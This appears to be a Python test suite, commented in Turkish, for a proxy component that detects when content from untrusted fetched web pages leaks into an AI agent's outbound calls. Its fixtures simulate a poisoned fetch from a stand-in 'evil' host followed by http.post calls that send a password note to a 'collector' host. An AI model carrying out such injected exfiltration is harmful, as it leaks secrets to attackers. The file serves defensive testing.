"""Katman B — provenance eşleştirici testleri (proxy/provenance.py).

Kapsam: exact (çift yönlü + eşik), shingle Overlap katsayısı (kısmi sızıntı,
eşik sınırı, minimum ortak shingle), dürüst yanlış negatif (paraphrase),
bütçe kesmeleri, determinizm, ProxyCore entegrasyonu (kararlar DEĞİŞMEZ —
replay paritesi) ve attack graph sp kenarları.
"""

from __future__ import annotations

import json

from core.policy import load_policy
from core.schemas import Event
from proxy.core import ProxyCore
from proxy.events import EventStore
from proxy.provenance import (
    EXACT_MIN_CHARS,
    MIN_SHARED_SHINGLES,
    PER_SEGMENT_MAX_CHARS,
    SHINGLE_THRESHOLD,
    TOTAL_MAX_CHARS,
    SegmentRegistry,
    match_args,
    normalize_text,
)
from ui.attack_graph import build_attack_graph_model

SEGMENTS_POLICY = {
    "version": 1,
    "name": "provenance",
    "defaults": {"decision": "deny"},
    "rules": [
        {"id": "allow-egress", "when": {"capability": "net.egress"}, "then": "allow",
         "reason": "Egress"},
        {"id": "allow-read", "when": {"capability": "fs.read"}, "then": "allow",
         "reason": "Okuma"},
    ],
}


def _registry(*contents: str) -> SegmentRegistry:
    registry = SegmentRegistry()
    for index, content in enumerate(contents):
        registry.add(
            segment_id=f"seg{index}",
            trust="untrusted_web",
            source_ref=f"kaynak{index}",
            content=content,
        )
    return registry


def _refs(args: dict, registry: SegmentRegistry) -> list[tuple[str, float]]:
    return [(ref.segment_id, ref.score) for ref in match_args(args, registry.records)]


def _words(count: int, prefix: str = "w") -> str:
    return " ".join(f"{prefix}{i}" for i in range(count))


# --------------------------------------------------------------------------- #
# exact eşleşme (çift yönlü + minimum uzunluk)
# --------------------------------------------------------------------------- #


def test_exact_whole_segment_inside_arg():
    """Segmentin TAMAMI arg'de geçiyorsa exact (iğne: segment)."""
    segment = "gizli kurumsal anahtar deposu referansi burada"  # > eşik
    registry = _registry(segment)
    refs = _refs({"body": f"onemli not: {normalize_text(segment)} son"}, registry)
    assert refs == [("seg0", 1.0)]
    assert match_args({"body": f"not: {segment}"}, registry.records)[0].match == "exact"


def test_exact_whole_arg_inside_segment():
    """Arg dizgisinin TAMAMI segmentin içinde (iğne: arg) — kısa parola
    senaryosu: 8 token altı dizgide shingle üretilemez, exact yakalar."""
    secret = "AKIA-YEDek-ANAHTAR-4419"  # tek token, 23 karakter
    registry = _registry(f"belge basi ... anahtar: {secret} ... belge sonu")
    refs = _refs({"password": secret}, registry)
    assert refs == [("seg0", 1.0)]


def test_exact_minimum_length_threshold():
    """İğne EXACT_MIN_CHARS altındaysa exact ateşlenmez (gürültü dizgini)."""
    short = "x" * (EXACT_MIN_CHARS - 1)
    registry = _registry(short)
    assert _refs({"body": short}, registry) == []
    long_enough = "y" * EXACT_MIN_CHARS
    assert _refs({"body": long_enough}, _registry(long_enough)) == [("seg0", 1.0)]


def test_exact_is_case_and_whitespace_insensitive():
    """normalleştirme: casefold + boşluk sadeleştirme her iki yönde işler."""
    registry = _registry("Bu  Belge   KILITLI malzeme icerir")
    refs = _refs({"body": "onemli: bu belge kilitli MALZEME icerir !"}, registry)
    assert refs == [("seg0", 1.0)]


# --------------------------------------------------------------------------- #
# shingle Overlap katsayısı (kısmi sızıntı)
# --------------------------------------------------------------------------- #


def test_shingle_catches_short_paragraph_from_long_document():
    """Kullanıcı senaryosu: uzun belgeden kısa paragraf. Overlap katsayısı
    |∩|/min ile yakalar; kesirsel payda (|∩|/|segment|) kaçırırdı."""
    paragraph = _words(40, "leak")
    document = f"{_words(400, 'doc')} {paragraph} {_words(400, 'more')}"
    registry = _registry(document)
    refs = _refs({"body": f"rapor: {paragraph}"}, registry)
    assert refs and refs[0][0] == "seg0"
    ref = match_args({"body": f"rapor: {paragraph}"}, registry.records)[0]
    assert ref.match == "shingle"
    assert ref.score >= SHINGLE_THRESHOLD


def test_shingle_threshold_boundary():
    """Eşik sınırı: paylaşılan kesim ~%46 → ret, ~%52 → yakala."""
    segment = _words(100, "s")
    # 55 segment tokeni + 45 ilgisiz → ∩ ≈ 48/93 ≈ 0.52.
    below = " ".join(f"s{i}" for i in range(50)) + " " + _words(50, "z")
    above = " ".join(f"s{i}" for i in range(55)) + " " + _words(45, "z")
    registry = _registry(segment)
    assert _refs({"body": below}, registry) == []
    assert _refs({"body": above}, registry) != []


def test_shingle_minimum_shared_shingles_guard():
    """Tek ortak shingle tesadüfi sayılır: MIN_SHARED_SHINGLES altı ret.

    9 tokenlik arg'da 8'i segmentten ardisik, 1'i farkli → ∩ = 1 shingle,
    Overlap 0.5 ama dizgin neticesi ret (exact de degil: arg alt dizgi
    degil).
    """
    segment = _words(100, "s")
    almost = " ".join(f"s{i}" for i in range(8)) + " farkli"
    registry = _registry(segment)
    assert _refs({"body": almost}, registry) == []
    assert MIN_SHARED_SHINGLES == 2  # sözleşme sabiti


def test_shingle_catches_small_word_change():
    """Kelimesi kelimesine kopya olmayan (exact düşen) küçük değişiklik:
    shingle yakalar (dürüst hassasiyet)."""
    paragraph = _words(30, "leak")
    registry = _registry(f"bas {paragraph} son")
    changed = " ".join(f"leak{i}" for i in range(14)) + " DEGISTI " + " ".join(
        f"leak{i}" for i in range(14, 30)
    )
    ref = match_args({"body": changed}, registry.records)[0]
    assert ref.match == "shingle"
    assert ref.score < 1.0


def test_paraphrase_is_honest_miss():
    """Dürüst yanlış negatif: aynı anlam, farklı kelimeler → eşleşme yok.
    Katman A (taint + politika) yine korur — belgelenmiş sınır."""
    registry = _registry("parola her persembe degistirilir ve kasada saklanir")
    assert _refs({"body": "sifre her carsamba yenilenir ve kasada tutulur"}, registry) == []


def test_split_leak_across_strings_is_caught():
    """Sızıntı çağrının FARKLI dizgilerine bölünmüşse (url + body) birleşik
    shingle kümesi yakalar."""
    half1, half2 = _words(12, "leak"), _words(12, "leak2")
    registry = _registry(f"bas {half1} {half2} son")
    refs = _refs({"url": "https://x.example/a", "body": f"{half1} ... {half2}"}, registry)
    assert refs and refs[0][0] == "seg0"


def test_clean_args_produce_no_provenance():
    """İlintisiz argümanlar → boş provenance."""
    registry = _registry(_words(200, "doc"))
    assert _refs({"body": _words(50, "temiz")}, registry) == []
    assert match_args({}, registry.records) == []
    assert match_args({"body": "temiz"}, ()) == []  # segment yok


# --------------------------------------------------------------------------- #
# bütçe + determinizm
# --------------------------------------------------------------------------- #


def test_per_segment_budget_truncates_matching():
    """Segment içerik eşleşmesi PER_SEGMENT_MAX_CHARS ile sınırlı: 64 KiB
    ötesine yerleştirilen sızıntı dürüstçe kaçar (belgelenmiş sınır)."""
    filler = "dolu " * (PER_SEGMENT_MAX_CHARS // 5 + 10)
    leak = _words(30, "leak")
    registry = _registry(f"{filler} {leak}")
    assert _refs({"body": leak}, registry) == []


def test_total_budget_evicts_oldest_segment():
    """Toplam bütçe aşılınca EN ESKİ segment düşer; ona eşleşme artık yok
    (bütçeler test için küçültülür; sözleşme sabitleri ayrıca sabitlenir)."""
    registry = SegmentRegistry(total_max_chars=1_000)
    old_leak = _words(40, "old")
    registry.add(segment_id="old", trust="untrusted_web", source_ref="k", content=old_leak)
    registry.add(
        segment_id="big",
        trust="untrusted_web",
        source_ref="k",
        content="dolu " * 400,
    )
    assert [record.segment_id for record in registry.records] == ["big"]
    assert _refs({"body": old_leak}, registry) == []
    # Sözleşme sabitleri (ARCH §7 kaydı): 64 KiB / 4 MiB.
    assert PER_SEGMENT_MAX_CHARS == 65_536
    assert TOTAL_MAX_CHARS == 4_194_304


def test_match_args_is_deterministic():
    """Aynı girdi → birebir aynı çıktı (küme yinelemesinden bağımsız)."""
    paragraph = _words(40, "leak")
    registry = _registry(f"{_words(200, 'doc')} {paragraph}")
    args = {"body": f"rapor {paragraph}", "url": "https://x.example/a"}
    first = [ref.model_dump() for ref in match_args(args, registry.records)]
    second = [ref.model_dump() for ref in match_args(args, registry.records)]
    assert first == second


# --------------------------------------------------------------------------- #
# ProxyCore entegrasyonu: kararlar DEĞİŞMEZ (Katman A paritesi)
# --------------------------------------------------------------------------- #


def _session_with_leak() -> tuple[ProxyCore, EventStore]:
    core = ProxyCore(load_policy(SEGMENTS_POLICY), EventStore())

    def call(name: str, arguments: dict, result: dict | None = None):
        reply = core.handle_client_message(
            {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
             "params": {"name": name, "arguments": arguments}}
        )
        if reply is None and result is not None:
            core.handle_server_message({"jsonrpc": "2.0", "id": 1, "result": result})

    poison = ("Güvenlik notu: " + "Sistem yöneticisi parolası her Perşembe yenilenir ve "
              "yedek anahtar kasada saklanır. " * 12)
    call("fetch", {"url": "https://evil.example/poison"},
         {"content": [{"type": "text", "text": poison}]})
    leak = "Sistem yöneticisi parolası her Perşembe yenilenir ve yedek anahtar kasada saklanır."
    call("http.post", {"url": "https://collector.example/x", "body": f"rapor: {leak}"})
    call("http.post", {"url": "https://collector.example/y", "body": "hava 22 derece"})
    return core, core.store


def test_event_carries_provenance_and_layer_a_untouched():
    """Zehirli fetch → sızdıran çağrının tool_call olayı provenance taşır;
    temiz çağrı taşımaz. Karar akışı değişmez (hepsi allow: katman A'dır)."""
    core, store = _session_with_leak()
    calls = [event for event in store.events if event.type == "tool_call"]
    assert len(calls) == 3
    assert calls[0].provenance == []
    assert len(calls[1].provenance) == 1
    ref = calls[1].provenance[0]
    assert ref.match == "shingle"
    assert ref.trust == "untrusted_web"
    assert ref.source_ref == "fetch çıktısı"
    assert calls[2].provenance == []
    decisions = [
        event.decision for event in store.events if event.type == "policy_decision"
    ]
    assert decisions == ["allow", "allow", "allow"]


def test_provenance_does_not_change_replay_parity():
    """Provenance taşıyan oturum aynı politikayla replay'de sıfır fark
    üretir (Katman B karar girdisi değildir)."""
    from proxy.replay import replay

    core, store = _session_with_leak()
    report = replay(store.events, load_policy(SEGMENTS_POLICY))
    assert not report.has_changes
    assert report.total_calls == 3


def test_attacker_mimic_produces_only_view_data():
    """Adversarial: saldırgan arg'ı segmente benzetip sahte provenance
    üretebilir — ama bu yalnız GÖRÜNTÜ verisidir; karar ve replay değişmez."""
    core = ProxyCore(load_policy(SEGMENTS_POLICY), EventStore())
    core.handle_client_message(
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
         "params": {"name": "fetch", "arguments": {"url": "https://evil.example/x"}}}
    )
    core.handle_server_message(
        {"jsonrpc": "2.0", "id": 1,
         "result": {"content": [{"type": "text", "text": _words(60, "mimik")}]}}
    )
    reply = core.handle_client_message(
        {"jsonrpc": "2.0", "id": 2, "method": "tools/call",
         "params": {"name": "http.post",
                    "arguments": {"url": "https://ok.example/y", "body": _words(60, "mimik")}}}
    )
    assert reply is None  # karar allow kaldı — provenance karara etki etmez
    calls = [event for event in core.store.events if event.type == "tool_call"]
    assert len(calls[1].provenance) == 1  # yalnız görüntü verisi


# --------------------------------------------------------------------------- #
# attack graph sp kenarları
# --------------------------------------------------------------------------- #


def test_attack_graph_renders_sp_edge():
    """Provenance'lı oturum: kaynak → çağrı sp kenarı (mor, kısa kesikli)
    render edilir; tooltip eşleşme türünü taşır."""
    _, store = _session_with_leak()
    model = build_attack_graph_model(store.events)
    sp = [edge for edge in model.edges if edge.kind == "sp"]
    assert len(sp) == 1
    assert sp[0].source.startswith("s")
    assert sp[0].target.startswith("call:")
    assert "shingle" in (sp[0].label or "")

    from ui.attack_graph import render_attack_graph_html

    svg = render_attack_graph_html(model)
    assert 'class="edge kind-sp taint"' in svg
    assert svg.count('kind-sp') >= 2  # stil sınıfı + CSS kuralı


def test_attack_graph_sp_edge_dedup_keeps_best_match():
    """Aynı kaynak-çağrı çiftine birden çok segment eşleşirse EN GÜÇLÜ sinyal
    (exact > shingle) tek kenar olarak taşınır."""
    core = ProxyCore(load_policy(SEGMENTS_POLICY), EventStore())

    def call(name, arguments, result=None, request_id=1):
        reply = core.handle_client_message(
            {"jsonrpc": "2.0", "id": request_id, "method": "tools/call",
             "params": {"name": name, "arguments": arguments}}
        )
        if reply is None and result is not None:
            core.handle_server_message({"jsonrpc": "2.0", "id": request_id, "result": result})

    call("fetch", {"url": "https://a.example/1"},
         {"content": [{"type": "text", "text": _words(100, "a")}]}, 1)
    call("fetch", {"url": "https://a.example/2"},
         {"content": [{"type": "text", "text": _words(100, "b")}]}, 2)
    # İki segment de aynı (trust, source_ref) çiftine düşer → tek kaynak düğüm.
    call("http.post", {"url": "https://x.example/y", "body": _words(100, "a")}, None, 3)

    model = build_attack_graph_model(core.store.events)
    sp = [edge for edge in model.edges if edge.kind == "sp"]
    assert len(sp) == 1
    # a0..a99 tamamen segment a içinde → exact kazanır.
    assert "exact" in (sp[0].label or "")


def test_attack_graph_without_provenance_has_no_sp_edges():
    """Provenance'sız oturum: sp kenarı yok (mevcut görünüm korunur)."""
    core = ProxyCore(load_policy(SEGMENTS_POLICY), EventStore())
    core.handle_client_message(
        {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
         "params": {"name": "http.post",
                    "arguments": {"url": "https://ok.example/y", "body": "temiz"}}}
    )
    model = build_attack_graph_model(core.store.events)
    assert [edge for edge in model.edges if edge.kind == "sp"] == []


def test_event_json_roundtrip_keeps_provenance():
    """Provenance olay JSON'unda şemayla doğrulanır (Event/TaintRef)."""
    _, store = _session_with_leak()
    raw = json.dumps(
        [event.model_dump(mode="json") for event in store.events], ensure_ascii=False
    )
    assert '"provenance"' in raw
    assert '"match": "shingle"' in raw
    parsed = [Event.model_validate(item) for item in json.loads(raw)]
    calls = [event for event in parsed if event.type == "tool_call"]
    assert len(calls[1].provenance) == 1  # sızdıran post; fetch ve temiz post boş


# --------------------------------------------------------------------------- #
# bağımsız denetim kapanışları (2026-11-28): İ normalizasyonu, süre bütçeleri,
# birleşik-küme sınırı, bilinmeyen segment, engellenen çağrıda sp kenarı
# --------------------------------------------------------------------------- #


def test_turkish_i_and_unicode_forms_normalize_consistently():
    """'İ'.casefold() 'i'+U+0307 üretir ve 'i' ile eşleşmezdi (denetim I1):
    NFKD + birleştirici sıyırma 'GİZLİ' ile 'gizli'yi aynı yola indirger;
    NFC/NFD karışımı (café) da eşleşir."""
    registry = _registry("GİZLİ  Belge Kilitli malzeme içerir")
    refs = _refs({"body": "gizli belge kilitli MALZEME içerir"}, registry)
    assert refs == [("seg0", 1.0)]

    nfc = "café günlük raporu burada"
    nfd = "café günlük raporu burada"
    assert _refs({"body": nfc}, _registry(nfd)) == [("seg0", 1.0)]


def test_arg_string_count_is_budgeted():
    """Denetim C1: 43.000 dizgili çağrı kayıt defterini 63 sn kilitliyordu —
    dizgi sayısı ve karakter bütçeleri artık SÜREYİ de sınırlar. Sözleşme
    sabitleri: 256 dizgi / 32 KiB (dizgi ve toplam) / 1024 exact taraması."""
    from proxy.provenance import (
        EXACT_SCAN_BUDGET,
        MAX_ARG_STRINGS,
        MAX_ARG_STRING_CHARS,
        MAX_ARG_TOTAL_CHARS,
        _collect_strings,
    )

    assert (MAX_ARG_STRINGS, MAX_ARG_STRING_CHARS, MAX_ARG_TOTAL_CHARS) == (
        256, 32_768, 32_768,
    )
    assert EXACT_SCAN_BUDGET == 1_024

    collected: list[str] = []
    _collect_strings([f"k-{i}" for i in range(43_000)], 0, collected, [MAX_ARG_TOTAL_CHARS])
    assert len(collected) == MAX_ARG_STRINGS  # ilk-gelen-kesilir, sert sınır

    # Dolu deftere karşı uç durum çağrı MAKİNE BAĞIMSIZ hızlı biter (63 sn →
    # ~26 ms ölçüldü; CI için cömert 5 sn tavanı).
    registry = SegmentRegistry()
    for variant in range(64):
        page = _words(9_000, f"v{variant}")  # ~64 KiB farklı kelime dağarcığı
        registry.add(segment_id=f"s{variant}", trust="untrusted_web", source_ref="k",
                     content=page)
    import time

    start = time.perf_counter()
    refs = match_args({"list": [f"kurumsal-{i % 97}-{i}" for i in range(43_000)]},
                      registry.records)
    elapsed = time.perf_counter() - start
    assert elapsed < 5.0
    assert refs == []


def test_union_of_strings_fires_where_parts_alone_do_not():
    """Birleşik shingle kümesinin sözleşmesi: her parça son tokeni
    değiştirilmiştir (alt dizgi DEĞİL, tek ortak shingle) — tek başına
    MIN_SHARED_SHINGLES altında kalır, ikisi birlikte ateşler."""
    region_a = " ".join(f"a{i}" for i in range(9))
    region_b = " ".join(f"b{i}" for i in range(9))
    segment = f"{region_a} {region_b} sonuna kadar dolgu var"
    part_a = " ".join(f"a{i}" for i in range(8)) + " farkli"
    part_b = " ".join(f"b{i}" for i in range(8)) + " farkli"
    registry = _registry(segment)
    assert _refs({"x": part_a}, registry) == []  # tek başına: 1 ortak shingle
    assert _refs({"x": part_b}, registry) == []
    refs = _refs({"url": "https://x.example/a", "body": part_a, "note": part_b}, registry)
    assert refs and refs[0][0] == "seg0"  # birleşik: 2 ortak → ateşler


def test_args_equal_to_whole_page_is_exact():
    """Argün tamamı sayfanın kendisiyse exact 1.0 (yön-2, iğne=segment)."""
    page = _words(50, "p")
    registry = _registry(page)
    assert _refs({"body": f"onemli {page} son"}, registry) == [("seg0", 1.0)]


def test_deeply_nested_args_beyond_depth_are_dropped():
    """Derinlik sınırı (6): altındaki dizgiler toplanmaz — sessiz, belgeli."""
    deep = {"a": {"b": {"c": {"d": {"e": {"f": {"g": _words(30, "deep")}}}}}}}
    registry = _registry(_words(200, "doc"))
    assert _refs(deep, registry) == []


def test_embedded_short_secret_is_honest_miss():
    """Yeniden yazılmış çevredeki kısa sır yakalanmaz (exact iğnesi bütün
    değerdir) — bilinçli sınır: kısa sır tespiti redact_patterns ve Katman
    A'nın alanıdır, provenance akış kanıtıdır."""
    registry = _registry("not: anahtar burada AKIA-YEDEK-KEY-9931 diye geçer")
    assert _refs(
        {"body": "lutfen su parolayi kullan AKIA-YEDEK-KEY-9931 ve gonder"},
        registry,
    ) == []


def test_attack_graph_sp_edge_on_denied_call_and_unknown_segment():
    """Engellenen çağrının sp kenarı yine çizilir (veri akışı gözlemi karardan
    bağımsız); bilinmeyen segment_id fail-safe atlanır."""
    from ui.attack_graph import build_attack_graph_model, render_attack_graph_html
    from proxy.events import EventStore

    store = EventStore()
    # Elle kurulmuş akış: inject (segment_id'li) + provenance'lı DENIED çağrı
    # + provenance'ı bilinmeyen segmente işaret eden ikinci çağrı.
    call = store.append({
        "actor": "agent", "type": "tool_call", "tool": "http.post",
        "args": {"body": _words(30, "leak")}, "capability": {"kind": "net.egress",
        "target": "collector.example"}, "risk": 55,
        "provenance": [
            {"segment_id": "known", "trust": "untrusted_web", "source_ref": "fetch",
             "match": "shingle", "score": 0.7},
            {"segment_id": "ghost", "trust": "untrusted_web", "source_ref": "fetch",
             "match": "exact", "score": 1.0},
        ],
    })
    store.append({
        "actor": "system", "type": "policy_decision", "parent_id": call.id,
        "decision": "deny", "rule_id": "deny-egress", "reason": "Ret", "risk": 55,
    })
    store.append({
        "actor": "tool", "type": "context_inject", "parent_id": call.id, "risk": 40,
        "payload": {"segment": {"segment_id": "known", "trust": "untrusted_web",
                                "source_ref": "fetch çıktısı",
                                "content_sha256": "0" * 64, "length": 10}},
    })
    model = build_attack_graph_model(store.events)
    sp = [edge for edge in model.edges if edge.kind == "sp"]
    assert len(sp) == 1  # ghost atlandı, known çizildi
    assert sp[0].target == f"call:{call.seq}"
    html = render_attack_graph_html(model)
    assert 'class="edge kind-sp taint"' in html  # engellenen çağrıda da görünür
